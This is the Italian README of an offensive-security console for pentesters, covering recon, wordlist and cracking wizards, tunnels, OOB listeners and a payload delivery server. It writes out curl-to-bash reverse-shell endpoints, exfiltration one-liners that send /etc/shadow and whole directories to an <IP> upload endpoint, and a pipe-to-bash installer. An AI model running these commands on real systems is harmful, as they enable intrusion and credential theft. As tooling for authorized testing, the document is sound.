<p align="center">
  <img src="assets/logo.svg" alt="SeaLion logo" width="200">
</p>

# SeaLion Console

![Version](https://img.shields.io/badge/dynamic/regex?url=https%3A%2F%2Fraw.githubusercontent.com%2FStarlix27%2FSeaLion_Console%2Fmain%2FVERSION&search=%28.*%29&label=version&color=brightgreen)

```
                                                     .====-:.
                                                  .==-###==+.:--
                                                 +.-*#%%*=:.:+%@*=
                                                *-++++*+===+#%%@*:.
                                                =+*++++-+#%*%#*. ..
                                                ++++*#*%#%%#*#+   .
                                               .++==+*-=#@@@%#*
                                               +++===-=+####%#*
                                             ===+=======+*####*
                                           .+=--=====++++***##+
                                         :=++=-----===+****##*+
                                    --+==++==========++***##**:
                           .====++++***-+*+==++++++++***####*=.
                       -*+********##*+=*#**+++******####%##+==.
                     ##########%####+=*######****#########*=+=
                   *%%###%%%%%%%%%%*=*%%###############%#*++=
                  +**#*+*##%%%%%%#**-%%%%%##########%%###*==#
                 #@@@@%#*+**#####**+*%@%@@@%%%####%%%##*#%@@#
               .***@@@  =+++**####%##@@%@@@@%%%%%%###*%@@@@@#
               ####%#@=      *+++*%#%@%%@@@@@%%%####+  =##@@#
               ##+-# %           %@@@@%%@@@@@@%*          *@%#
                              =%%#%@@%*@*                   .%%%#*+=-..
                           .#%@%######@+
                        -*#######%@%:
                    =###%%%+.
```

**Personal tool vault per pentester.** Console interattiva per gestire e consultare tool di sicurezza offensiva, automatizzare la reconnaissance, creare wordlist, gestire tunnel e listener OOB e servire payload di post-exploitation.

### Funzionalità principali

- **47 tool integrati** con installazione guidata e documentazione locale.
- **Recon automatica** con profili Fast, Medium e Full, enumerazione mirata dei servizi e report.
- **Quick Delivery, Loot, Tunnel e Pivot** per supportare le attività su ambienti autorizzati.
- **Catch OOB** con listener TCP, DNS, FTP e SMB eseguibili in parallelo.
- **Wordfind, Wordgen, Passfind e BURP** per scegliere e costruire wordlist e comandi.
- **SLWeb responsive** con documentazione, payload, loot, log, PET e terminale di navigazione.
---

## Download veloce
```bash
curl https://file.ax/slconsole | bash
```

## Installazione

```bash
git clone https://github.com/Starlix27/SeaLion_Console.git
cd SeaLion_Console
bash setup.sh
```

`setup.sh` crea i comandi `slconsole` e `sealsay` in `~/.local/bin/` e aggiorna il PATH. Installa anche `chafa` se mancante.

Per applicare subito senza riaprire il terminale:

```bash
source ~/.bashrc
```

**Requisiti:** Python 3.10+, Linux (WSL supportato). `chafa` per animazione Ctrl+C (installato automaticamente). `rich` opzionale per rendering Markdown migliorato (`pip install rich`).

**Dipendenze esterne (stile requirements.txt):** ogni modulo che usa programmi esterni ha il suo file con il comando per installare tutto in una botta sola:

| File | Copre | Installa tutto con |
|------|-------|--------------------|
| `requirements.txt` | SLConsole generale | `grep -vE '^\s*(#|$)' requirements.txt \| xargs sudo apt install -y` |
| `report/requirements.txt` | SLReport (PDF) | `grep -vE '^\s*(#|$)' report/requirements.txt \| xargs sudo apt install -y` |
| `static/slrecon-requirements.txt` | SLRecon | `grep -vE '^\s*(#|$)' static/slrecon-requirements.txt \| xargs sudo apt install -y` |

**Auto-update:** all'avvio slconsole esegue sempre `git pull` dal repository SeaLion_Console. Eventuali modifiche locali non committate vengono messe da parte (stash automatico) e ripristinate dopo l'aggiornamento, senza perdere il lavoro.

---

## Utilizzo

```bash
slconsole              # Avvia la console interattiva
sealsay "ciao"        # Stampa un messaggio con il sealion ASCII art
slconsole list         # Elenca i tool disponibili
slconsole search <q>   # Cerca tool per nome o descrizione
slconsole vuln smb     # Cheatsheet vulnerabilità SMB
slconsole vuln list    # Elenca tutti i protocolli per categoria
slconsole recon <IP>   # Avvia la reconnaissance automatica
slconsole reconfind 445 # Suggerisce tool e comandi per porta/servizio/task
slconsole report new "Acme Corp" # Crea un report di pentest dal template
slconsole --version    # Versione
```

### Console interattiva

```
slconsole> list                   # Mostra tutti i tool
slconsole> search scanner         # Ricerca full-text
slconsole> use nmap               # Seleziona un tool
slconsole(nmap)> install          # Installa il tool selezionato
slconsole> vuln ftp               # Cheatsheet FTP
slconsole> vuln list              # Elenca protocolli per categoria
slconsole> notes <argomento>      # Guide e appunti (es. notes privilege-escalation)
slconsole> gtfobins find suid     # Payload privesc/SUID/sudo offline (install gtfobins)
slconsole> linseal -i             # Enum Linux guidata, ogni comando spiegato
slconsole> find <parola>          # Cerca in vuln, tool e notes
slconsole> serve on               # Avvia il server HTTP di delivery
slconsole> serve list             # Mostra file serviti con curl
slconsole> loot                   # Elenca file ricevuti dalla vulnbox
slconsole> loot read <nome|num>   # Mostra contenuto di un file loot
slconsole> recon <target>         # Recon automatica e report finale
slconsole> reconfind <query>      # Cerca tool per porta, servizio o attività
slconsole> tunnel on <porta>      # Port forwarding reverse con chisel
slconsole> pivot on               # Tunneling IP con ligolo-ng
slconsole> catch tcp on           # Listener OOB TCP in background
slconsole> wordfind http://target # Wizard wordlist per fuzzing/bruteforce
slconsole> passfind               # Wizard password cracking
slconsole> wordgen                # Wizard per creare e trasformare wordlist
slconsole> burp                   # Profiler di password basato sul target
slconsole> report new             # Wizard: cliente, box, date → report dal template
slconsole> report add <nome>      # Wizard: aggiungi un finding (severity auto)
slconsole> report edit <nome>     # Apre il report in VS Code
slconsole> report build <nome>    # Genera il PDF del report
slconsole> pet                    # Il tuo sealion virtuale
slconsole> back                   # Torna alla console principale
```

| Tasto | Azione |
|-------|--------|
| **ESC ESC** | Esci da slconsole |
| **Ctrl+C** | Animazione ~spin~ (premi di nuovo per fermarla) |
| **Freccia Su/Giu** | Naviga la cronologia comandi |
| **Tab** | Autocompletamento comandi |

---

## Quick-Delivery Server (`serve`)

Server HTTP in background per post-exploitation. Serve payload dinamici e file statici dalla cartella `static/`, pronti da scaricare via `curl` dal target.

```
slconsole> serve on                          # Avvia (seleziona interfaccia di rete)
slconsole> serve on --port 9090 --lport 4444 # Porta e LPORT custom
slconsole> serve off                         # Arresta
slconsole> serve status                      # Stato corrente
slconsole> serve port [porta]                # Mostra o cambia la porta del server
slconsole> serve fetch                       # Scarica tool di post-exploitation in static/
slconsole> serve list                        # Elenca file con comandi curl pronti
slconsole> serve help                        # Documentazione completa
```

### Endpoint dinamici

| Endpoint | Curl |
|----------|------|
| `/upgrade` | `curl http://<IP>:2727/upgrade \| bash` — upgrade shell (socat/python pty) |
| `/upgrade2` | `curl http://<IP>:2727/upgrade2 \| bash` — upgrade in-place (no nuova connessione) |
| `/rev` | `curl http://<IP>:2727/rev \| bash` — reverse shell Bash |
| `/sh` | `curl http://<IP>:2727/sh \| bash` — reverse shell Python |
| `/upload` | `curl -F "file=@/path/file" http://<IP>:2727/upload` — upload file dalla vulnbox |

### File statici

Qualsiasi file messo nella cartella `static/` viene automaticamente servito e mostrato in `serve list` e `serve on` con il comando curl corretto:
- `.sh` → `curl http://<IP>:2727/file.sh | bash`
- `.exe` → `curl http://<IP>:2727/file.exe -o file.exe`
- binari → `curl http://<IP>:2727/file -o file && chmod +x file`

Usa `serve fetch` per scaricare automaticamente linpeas, winpeas, pspy, linenum e altri.

---

## Loot — Upload dalla Vulnbox (`loot`)

Endpoint `/upload` per ricevere file dalla macchina vittima. I file vengono salvati nella cartella `loot/` con timestamp e IP sorgente, consultabili da console, web e filesystem.

### Upload dalla vulnbox

```bash
# Upload file singolo (multipart form — il più comune)
curl -F "file=@/etc/passwd" http://<IP>:2727/upload

# Upload via pipe (utile per output di comandi)
cat /etc/shadow | curl -X POST -d @- http://<IP>:2727/upload/shadow.txt

# Upload con PUT (nome file nell'URL)
curl -T /tmp/database.db http://<IP>:2727/upload/database.db

# Esfiltra cartelle intere via tar
tar czf - /etc /var/log | curl -X POST -d @- http://<IP>:2727/upload/exfil.tar.gz

# Upload multipli in un colpo solo
for f in /etc/passwd /etc/shadow /etc/hosts; do
    curl -F "file=@$f" http://<IP>:2727/upload
done
```

I file vengono salvati con il formato `<IP>_<DATA>_<ORA>_<NOME>`, ad esempio `10.10.14.5_2024-01-15_14-30-22_passwd`.

### Gestione loot dalla console

```
slconsole> loot                   # Elenca i file ricevuti
slconsole> loot read <nome|num>   # Mostra il contenuto di un file
slconsole> loot clear             # Elimina tutti i file loot
slconsole> loot help              # Documentazione completa
```

---

## Wordfind — Wizard Wordlist (`wordfind`)

Wizard interattivo che in base al target, scopo, tecnologia e intensità suggerisce le wordlist giuste da SecLists e genera comandi pronti per fuzzing e bruteforce.

```
slconsole> wordfind http://10.10.11.42
slconsole> wordfind https://target.htb
slconsole> wordfind http://10.10.11.42/login
slconsole> wordfind http://10.10.11.42/api/v1
```

### Flusso del wizard

Il wizard fa domande diverse in base allo scopo selezionato:

| Step | Domanda | Quando |
|------|---------|--------|
| Scopo | Directory/subdomain/vhost/parametri/username/password/API | Sempre |
| Tecnologia | PHP/ASP/Java/Python/Node/WordPress/Joomla/generico | Solo per directory |
| Tipo API | REST/GraphQL/Swagger | Solo per API |
| Contesto password | Login web/servizio di rete/hash offline | Solo per password |
| Lingua | Inglese/Italiano/Spagnolo/Tedesco/Francese/misto | Solo per password |
| Username | Testo libero | Solo per password |
| Intensità | Veloce/media/completa | Sempre |

### Tool supportati nei comandi generati

| Scopo | Tool |
|-------|------|
| **Directory/file** | gobuster, ffuf, dirb, feroxbuster, wfuzz, dirsearch |
| **Sottodomini** | gobuster, ffuf, wfuzz, amass, dnsenum |
| **Virtual Host** | gobuster, ffuf, wfuzz |
| **Parametri** | ffuf, wfuzz, arjun |
| **Password web** | hydra, ffuf, wfuzz, medusa |
| **Password servizi** | hydra, medusa, ncrack, crackmapexec |
| **Hash offline** | john, hashcat |
| **API** | ffuf, gobuster, wfuzz, feroxbuster |

### Esempio

```
slconsole> wordfind http://10.10.11.42

  [1] Cosa stai cercando?    → Directory / file
  [2] Tecnologia?            → PHP
  [3] Intensità?             → Media

  ┌─ Risultato ────────────────────────────────┐

  Wordlist consigliate:
    [1] DirBuster-2007_directory-list-2.3-medium.txt  (220k)
    [2] common.txt                      (4.7k)
    [3] PHP.fuzz.txt                    (274)

  Estensioni: .php,.phtml,.txt,.bak,.php.bak

  Comandi pronti:

    gobuster dir -u http://10.10.11.42 \
      -w .../DirBuster-2007_directory-list-2.3-medium.txt -x php,txt,bak -t 50

    ffuf -u http://10.10.11.42/FUZZ \
      -w .../DirBuster-2007_directory-list-2.3-medium.txt -e .php,.txt,.bak -t 50 -c

  └────────────────────────────────────────────┘
```

---

## Passfind — Wizard Password Cracking (`passfind`)

Wizard interattivo per password cracking. Genera comandi pronti per John The Ripper, Hashcat, Hydra, Medusa, ncrack e crackmapexec in base allo scenario.

```
slconsole> passfind
```

### Scopi disponibili

| Scopo | Cosa fa |
|-------|---------|
| **Hash** | Identifica formato hash → sceglie attacco (wordlist, mask, incremental) → genera comandi john + hashcat |
| **File protetto** | SSH key, PDF, Office, ZIP, RAR, 7z, KeePass, PuTTY → estrazione con *2john + cracking |
| **Archivio/disco** | BitLocker, TrueCrypt, LUKS, OpenSSL enc → estrazione hash + cracking + mount |
| **Servizio di rete** | SSH, RDP, FTP, SMB, HTTP, MySQL, WinRM, VNC → hydra/medusa/ncrack/crackmapexec |

### Esempio

```
slconsole> passfind

  [1] Cosa devi crackare?     → Hash
  [2] Hai l'hash?             → Sì, identificalo
  [3] Formato?                → NTLM
  [4] Attacco?                → Wordlist + regole
  [5] Intensità?              → Completa

  ┌─ Risultato ────────────────────────────────┐

  Comandi pronti:

    # john (wordlist + rules)
    john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt --rules hash.txt

    # hashcat (wordlist + rules)
    hashcat -a 0 -m 1000 hash.txt /usr/share/wordlists/rockyou.txt \
      -r /usr/share/hashcat/rules/best64.rule

  └────────────────────────────────────────────┘
```

---

## Reconnaissance (`recon` e `reconfind`)

`recon` esegue una pipeline di ricognizione con output live, follow-up specifici per i servizi trovati e report salvabili. Le attività basate su wordlist possono essere eseguite in una shell separata e fermate con Invio senza interrompere il resto della recon.

```bash
slconsole> recon 10.10.11.42                 # Profilo Full
slconsole> recon 10.10.11.42 --medium        # Profilo bilanciato
slconsole> recon 10.10.11.42 --fast          # Top port e controlli web essenziali
slconsole> recon 10.10.11.42 --gentle        # Poco rumore: ritmo lento, niente login o wordlist
slconsole> recon 10.10.11.42 --wordlists     # Directory, VHost, WordPress e parametri
slconsole> recon 10.10.11.42 --phase web     # Solo una fase
slconsole> recon status                      # Elenca le scansioni salvate
slconsole> recon report 12                   # Rilegge un report (12, #12, 0012 o target)
slconsole> recon medium -i                    # Mostra il piano senza eseguirlo
```

`--gentle` prova 1000 porte TCP a massimo 20 pacchetti al secondo, poi legge versioni, titolo, header e
informazioni che i servizi dichiarano da soli. Non fa login (nemmeno anonimi), wordlist, UDP, `wafw00f` o
script intrusivi. Riduce il rumore, ma un IDS può comunque rilevarlo.

### Archivio delle scansioni

Le porte TCP vengono cercate una sola volta (RustScan, oppure nmap a massimo 1000 pacchetti
al secondo). `recon <target> --compare` ripete lo scan con e senza ping/ARP, triplicando il traffico.

Ogni scansione riceve un numero progressivo e viene salvata in `recon/<id>/`:

```
recon/
├── counter.txt          # ultimo numero assegnato
└── 0001/
    ├── meta.json        # stato della scansione e di ogni step
    ├── events.ndjson    # un evento JSON per riga (porte, script, share, warning…)
    ├── mirror/          # copia del sito (httrack)
    └── raw/             # XML di nmap, output dei tool, report.txt
```

Con `serve on` le scansioni sono consultabili in tempo reale da SLWeb:

| Pagina | Contenuto |
|--------|-----------|
| `/recon` | Elenco e ricerca per numero (`1`, `#12`, `0012`) o target |
| `/recon/<id>` | Pagina live: per ogni porta il servizio, una didascalia e che cosa è stato trovato |
| `/recon/<id>?view=log` | Registro eventi, filtrabile: `?type=smb&port=445&state=share&q=password` |
| `/api/recon/<id>?after=<seq>` | Stessi eventi in JSON, con gli stessi filtri |
| `/recon/<id>/raw/<file>` | File grezzo come testo |

Il pulsante **Elimina** cancella la cartella `recon/<id>/`. Una scansione in corso va prima fermata; il suo
numero non viene riutilizzato e i report già caricati in `loot/` restano.

La fase SMB prova una null session e poi `guest`; con delle credenziali usa quelle:

```bash
export SLRECON_SMB_USER=mario SLRECON_SMB_PASS='...' SLRECON_SMB_DOMAIN=CORP
```

Gli scan SYN, UDP, ACK e il rilevamento OS richiedono root: senza, `recon` usa `-sT` e salta gli altri.
Le cartelle `recon/` e `loot/` contengono dati dei target: sono escluse da git e dalla build statica.

### Grafo di BloodHound

`/bloodhound` (menu **Server**) mostra come grafo i dati di `bloodhound-python`, `bloodhound-ce-python` e SharpHound,
senza installare BloodHound:

1. compila dominio, utente, password e IP: la pagina prepara il comando `bloodhound-python` (nulla viene inviato al server);
2. carica lo zip o i `.json`, dalla pagina o con il comando `curl` indicato;
3. cerca il tuo utente per vedere che cosa controlla, il percorso verso Domain Admins, chi lo controlla.

Un clic su una freccia spiega il permesso e mostra i comandi per sfruttarlo. Le raccolte sono in `bloodhound/<id>/`,
esclusa da git. I percorsi ADCS (certificati) non vengono calcolati: usa `certipy find -vulnerable`.

`reconfind` parte invece da una porta, un servizio, una tecnologia o un'attività e propone tool, cheatsheet e comandi pronti:

```bash
slconsole> reconfind 445
slconsole> reconfind wordpress
slconsole> reconfind active directory
slconsole> reconfind smb brute
slconsole> reconfind privesc
```

---

## Tunnel e Pivot

| Comando | Tecnologia | Utilizzo |
|---------|------------|----------|
| `tunnel on <porta>` | chisel | Espone localmente una singola porta TCP del target |
| `pivot on` | ligolo-ng | Crea un'interfaccia TUN per raggiungere una rete interna |
| `pivot route add <CIDR>` | ligolo-ng | Aggiunge una rotta alla rete raggiungibile dal target |

Workflow essenziale:

```bash
slconsole> serve on
slconsole> tunnel fetch                 # Scarica chisel in static/
slconsole> tunnel on 8080 --local-port 9001

slconsole> pivot fetch                  # Scarica proxy e agent ligolo-ng
slconsole> pivot on
slconsole> pivot session
slconsole> pivot route add 172.16.0.0/24
slconsole> pivot off
```

Usa `tunnel help` o `pivot help` per prerequisiti, stato, chiusura e comandi da copiare sul target autorizzato.

---

## Catch — Listener OOB (`catch`)

Avvia listener in background per confermare vulnerabilità blind e osservare callback. Più listener possono funzionare contemporaneamente al server HTTP.

| Tipo | Porta predefinita | Scopo |
|------|:-----------------:|-------|
| TCP | 4444 | Callback generiche per RCE, SSRF e SSTI |
| DNS | 53 | Query OOB, token di correlazione ed esfiltrazione DNS |
| FTP | 2121 | Callback ed esfiltrazione da parser XML |
| SMB | 445 | Connessioni UNC e cattura NTLMv2 |

```bash
slconsole> catch tcp on
slconsole> catch dns on --port 5353
slconsole> catch dns token
slconsole> catch status
slconsole> catch logs dns
slconsole> catch off
```

I listener e i relativi log sono consultabili anche dalla pagina `/catch` di SLWeb.

---

## Wordgen e BURP

`wordgen` crea o trasforma wordlist tramite un wizard con 16 metodi, tra cui CeWL, Crunch, CUPP, regole John/Hashcat, Maskprocessor, Princeprocessor, Username Anarchy, rsmangler e combinazioni Bash/Python.

```bash
slconsole> wordgen
```

`burp` (**Better User Research Password**) genera una wordlist mirata usando informazioni autorizzate sul target: nomi, date, familiari, animali, azienda e parole chiave. I livelli Fast, Medium e Full controllano quantità e profondità delle permutazioni.

```bash
slconsole> burp
```

Il profiler BURP è disponibile anche in SLWeb all'indirizzo `/burp`.

---

## Report — Report di Penetration Test (`report`)

`report` crea e gestisce **report di pentest professionali** partendo dal template SLCtrl (Markdown → PDF, stile sample report HackTheBox, contenuti in italiano). I report vivono in `reports/<cliente>/` dentro il progetto, con una sottocartella `evidence/` per screenshot e prove.

```bash
slconsole> report new                 # Wizard: nome cliente → inserito automaticamente ovunque
slconsole> report add acme-corp       # Wizard: aggiungi un finding (titolo, severity, CWE, CVSS...)
slconsole> report list                # Elenca i report (box, n. finding, PDF)
slconsole> report sync acme-corp      # Rigenera i blocchi automatici dal meta.json
slconsole> report edit acme-corp      # Apre la cartella del report in VS Code (o derivati)
slconsole> report build acme-corp     # Compila il PDF (pandoc + weasyprint)
slconsole> report path acme-corp      # Mostra il percorso del file .md
```

**Wizard di creazione** — `report new` chiede in sequenza: nome del cliente (inserito automaticamente in cover e in tutto il documento), tipo di test, approccio **black / grey / white box** (il testo della sezione Approccio si adatta da solo), dominio target (derivato automaticamente, es. `ACME.LOCAL`) e date del test.

**Finding e severity automatiche** — `report add` guida nell'inserimento di ogni finding (titolo, severità, CWE, CVSS, descrizione, impatto, asset, remediation, evidenze). I conteggi per severità, la tabella di riepilogo e il testo dell'Executive Summary ("*N* finding... *1* a rischio critico...") **si aggiornano automaticamente** nel .md a ogni aggiunta.

**Finding da Metasploit (offline)** — sia da console (`report add`) sia dal wizard SLWeb puoi cercare CVE e moduli nel **database locale di Metasploit** (cache `~/.msf4/store/modules_metadata.json`, oppure `msfconsole` come fallback): nessuna chiamata a Internet. Scegliendo un modulo vengono precompilati **tutti i campi** del finding: titolo, descrizione, severità (dal rank), CVE, **CWE** (dai riferimenti del modulo o stimata dal tipo di vulnerabilità), **CVSS 3.1 stimato** (dal rank MSF, marcato come *stima*), **impatto**, **remediation**, **asset** (dal perimetro) e **riferimenti** (NVD, bollettini MS, Exploit-DB). Lo stesso riempimento avviene in automatico anche in fase di build/anteprima per i campi lasciati vuoti, senza mai sovrascrivere il testo inserito a mano.

**Immagini con didascalia** — ogni finding può avere più immagini evidenza, ognuna con la propria descrizione sotto (caricabili dal wizard o copiate in `evidence/` da console).

**Sezioni vuote nascoste** — le sezioni lasciate vuote nel wizard (walkthrough, remediation, appendici B–E, considerazioni...) **non compaiono nel PDF**: né il titolo né spazi vuoti.

**Stile del report** — dalla sezione *Stile* del wizard SLWeb scegli il **colore principale** del documento (blu navy, rosso, nero, verde, giallo/ambra — tutta la palette deriva da questa scelta), carichi il **logo** per la cover e imposti **autore, azienda e firma** (blocco firma generato in automatico a fine report).

**Dati dinamici nel .md** — i blocchi racchiusi tra i marcatori `@@AUTO:nome@@` ... `@@/AUTO:nome@@` sono generati automaticamente (cliente, approccio, perimetro, riepilogo severity, schede finding) e non vanno modificati a mano: vengono rigenerati dal sync. I blocchi `@@SEZ:nome@@` ... `@@/SEZ:nome@@` contengono invece testo libero, editabile in VS Code o dal wizard SLWeb. I dati strutturati vivono in `reports/<cliente>/meta.json`.

- `report edit` cerca nel PATH `code`, `codium`, `vscodium`, `code-insiders` e `cursor`: il report si apre direttamente in VS Code per editarlo velocemente (funziona anche da WSL).
- **Evidenze**: salva gli screenshot in `reports/<cliente>/evidence/` e referenziali con path relativi alla root del progetto.
- **Dipendenze per il PDF**: `pandoc` e `weasyprint` (`sudo apt install pandoc weasyprint` oppure `pip install weasyprint`).

I report si creano e compilano interamente anche da **SLWeb** alla pagina `/report`: creazione dal form (con scelta del box) e **wizard guidato** che compila il report **una sezione alla volta** — Cliente & Test, Approccio, Perimetro, Finding (con ricerca CVE/Metasploit offline, severity e conteggi live, immagini con didascalia), Walkthrough, Remediation, Appendici, Stile (colori, logo, autore, firma), Considerazioni finali — con **anteprima live affiancata** (copertina inclusa, colori dello Stile applicati in tempo reale) che **segue la sezione in modifica** (step corrente o cursore nel markdown) e generazione del PDF. Lo step **Markdown** è un editor vero: syntax highlight, Tab per indentare, liste che continuano con Invio, scorciatoie Ctrl+B/I/E/K, status bar riga/colonna e toolbar per titoli, blocchi codice/payload e immagini con didascalia.

---

## SLWeb — Piattaforma Web

**SLWeb** (SeaLionWeb) è la piattaforma web integrata in SeaLion Console. Si avvia automaticamente insieme alla console sulla porta `2727` e permette di consultare tutti i contenuti dal browser.

### Cosa offre

| Sezione | URL | Contenuto |
|---------|-----|-----------|
| **Home** | `/` | Mascotte sealsay con tips, terminale interattivo per navigare |
| **Notes** | `/notes/` | Guide e appunti (footprinting, shells, password cracking...) |
| **Vuln** | `/vuln/` | Cheatsheet per protocolli vulnerabili |
| **Tools** | `/tools/` | Documentazione di tutti i tool installabili |
| **Static** | `/static/` | Gestione file statici (crea, importa, modifica, elimina) |
| **Delivery** | `/delivery` | Pannello curl per post-exploitation |
| **Loot** | `/loot/` | File ricevuti dalla vulnbox (visualizza, scarica, elimina) |
| **Catch** | `/catch` | Stato e log live dei listener OOB TCP, DNS, FTP e SMB |
| **Logs** | `/logs` | Log delle richieste gestite dal server |
| **BURP** | `/burp` | Profiler visuale per generare wordlist mirate |
| **Report** | `/report` | Wizard guidato sezione per sezione, finding da CVE Metasploit (offline), stile/logo/firma, anteprima e PDF |
| **Pet** | `/pet` | SeaLion virtuale, statistiche, azioni e minigiochi |
| **Search** | `/search` | Ricerca unificata in notes, vulnerabilità e tool |

### Come accedere

SLWeb si avvia in automatico quando si lancia `slconsole`. Il link viene mostrato nel banner:

```
  SLWeb: http://<IP>:2727
```

Dalla CLI, ogni volta che si apre un file `.md` (con `vuln`, `notes` o `tool`), viene mostrato anche il link diretto alla pagina web corrispondente.

Il terminale della Home supporta suggerimenti filtrati: premendo Invio viene eseguito il primo risultato compatibile, oppure quello selezionato con le frecce. Anche il terminale PET usa lo stesso comportamento senza interferire con gli input dei giochi.

SLWeb è responsive: su telefono il SeaLion rimane ben visibile, i contenuti si adattano alla larghezza disponibile e il minigame usa controlli touch-friendly.

### Rendering Markdown

I contenuti `.md` vengono renderizzati in stile Notion con syntax highlighting per i blocchi di codice, tabelle formattate e navigazione breadcrumb.

### Build statica

La stessa interfaccia può essere generata in `site/` per GitHub Pages o hosting statico:

```bash
python3 build_site.py

# Repository ospitato sotto un percorso, per esempio /SeaLion/
SITE_BASE_PATH=/SeaLion/ python3 build_site.py
```

---

## Pet — Il tuo SeaLion virtuale (`pet`)

Mascotte virtuale che vive nella console. **Non muore mai**: le statistiche partono al 50% e scendono lentamente ogni giorno, ma il minimo è 0% — peggio di così diventa solo un *Very Sad Sealion :(*.

```
slconsole> pet                  # Stato (felicità, sazietà, umore)
slconsole> pet feed             # Nutrisci — 1 volta al giorno dice AAAAAA
slconsole> pet play             # Gioca con lui (+felicità)
slconsole> pet annoy            # Infastidisci (-5 felicità, GRRRRRRR)
slconsole> pet spin             # Barrel roll in GIF (come Ctrl+C)
slconsole> pet say <testo>      # Fai dire qualcosa al sealion
slconsole> pet game             # Minigiochi: indovina il numero, morra cinese, testa o croce
slconsole> pet name <nome>      # Rinomina il sealion
slconsole> pet help             # Documentazione
```

Le statistiche sono salvate in un singolo file: `~/.sealionconsole/pet.json`.

Nel portale SLWeb il PET dispone inoltre di un terminale dedicato, animazioni ASCII e dei giochi Blackjack, Wordle, Guess e 8Ball.

---

## Tool inclusi (46)

| Categoria | Tool |
|-----------|------|
| **Ricognizione & OSINT** | nmap, rustscan, rustnet, shodan, theHarvester, recon-ng, finalrecon, whois, amass |
| **DNS, Web Fuzzing & Crawling** | dnsenum, gobuster, ffuf, feroxbuster, dirsearch, wfuzz, nikto, scrapy, httrack, nuclei |
| **Enumerazione Servizi** | enum4linux-ng, smbmap, crackmapexec/netexec, onesixtyone, braa, ssh-audit, rdp-sec-check |
| **Accesso Remoto & Post-Exploitation** | evil-winrm, impacket, odat, xfreerdp |
| **Privilege Escalation** | linpeas, gtfobins (database offline di gtfobins.org, comando `gtfobins`) |
| **Password Cracking & Wordlist** | john, hashcat, hashid, hydra, ncrack, medusa, cewl, seclists, htb-wordlists |
| **Web Application** | wafw00f, arjun |
| **Framework** | msfconsole |
| **Altro** | basics |

---

## Protocolli vulnerabili (`vuln`) — 15

| Categoria | Protocolli |
|-----------|-----------|
| **Trasferimento File** | ftp, smb, nfs |
| **DNS & Ricognizione** | dns |
| **Email** | smtp, imap-pop3 |
| **Monitoraggio Rete** | snmp |
| **Database** | mysql, mssql, oracle-tns |
| **Accesso Remoto** | ssh, rdp, winrm, wmi |
| **Hardware & Management** | ipmi |

Ogni cheatsheet include: descrizione, porte, vulnerabilità comuni, comandi di enumerazione e tool consigliati.

---

## Aggiungere contenuti

### Nuovo tool

Crea una sottocartella in `tool/` con due file:

```
tool/mio-tool/
├── help.md        # Documentazione in Markdown
└── install.py     # Script di installazione
```

Il tool apparira automaticamente in `slconsole list`.

### Nuovo protocollo vulnerabile

Crea un file `.md` in `vuln/`:

```
vuln/mio-protocollo.md
```

### File statici per il server

Metti qualsiasi file nella cartella `static/` — apparira automaticamente in `serve list` e sara servito dal Quick-Delivery Server.

---

## Struttura del progetto

```
SeaLion_Console/
├── sealion.py              # Console principale e routing dei comandi
├── http_server.py          # Quick-Delivery, listener e SLWeb dinamico
├── build_site.py           # Generatore della versione statica di SLWeb
├── setup.sh                # Installer (crea comandi slconsole e sealsay)
├── pyproject.toml          # Metadata pacchetto
├── README.md
│
├── lib/                     # Moduli per PET, recon, catch, BURP e wizard
│   ├── recon.py            #   comando recon e archivio delle scansioni
│   ├── recon_probes.py     #   sonde mail e SMB
│   ├── reconfind.py
│   ├── serve.py
│   ├── catch.py
│   ├── burp.py
│   └── wizards.py
│
├── scripts/
│   ├── import_pentest_questions.py
│   └── rebalance_pentest_questions.py
│
├── tool/                   # 47 tool — ogni sottocartella contiene:
│   ├── nmap/
│   │   ├── help.md     #   documentazione
│   │   └── install.py  #   script di installazione
│   └── ...
│
├── notes/                  # Guide e appunti in Markdown
├── vuln/                   # 15 protocolli — un file .md per ognuno
│   ├── ftp.md
│   ├── smb.md
│   └── ...
│
├── static/                 # Payload e script serviti dal Quick-Delivery
│   ├── linseal.sh
│   └── slrecon.sh
│
├── loot/                   # File ricevuti dalla vulnbox via /upload
│   └── ...
│
├── recon/                  # Scansioni numerate (creata al primo recon)
│   └── ...
│
└── assets/                 # ASCII art, frame animati, tips e GIF
    ├── sealion_say.txt
    └── spinning.gif
```
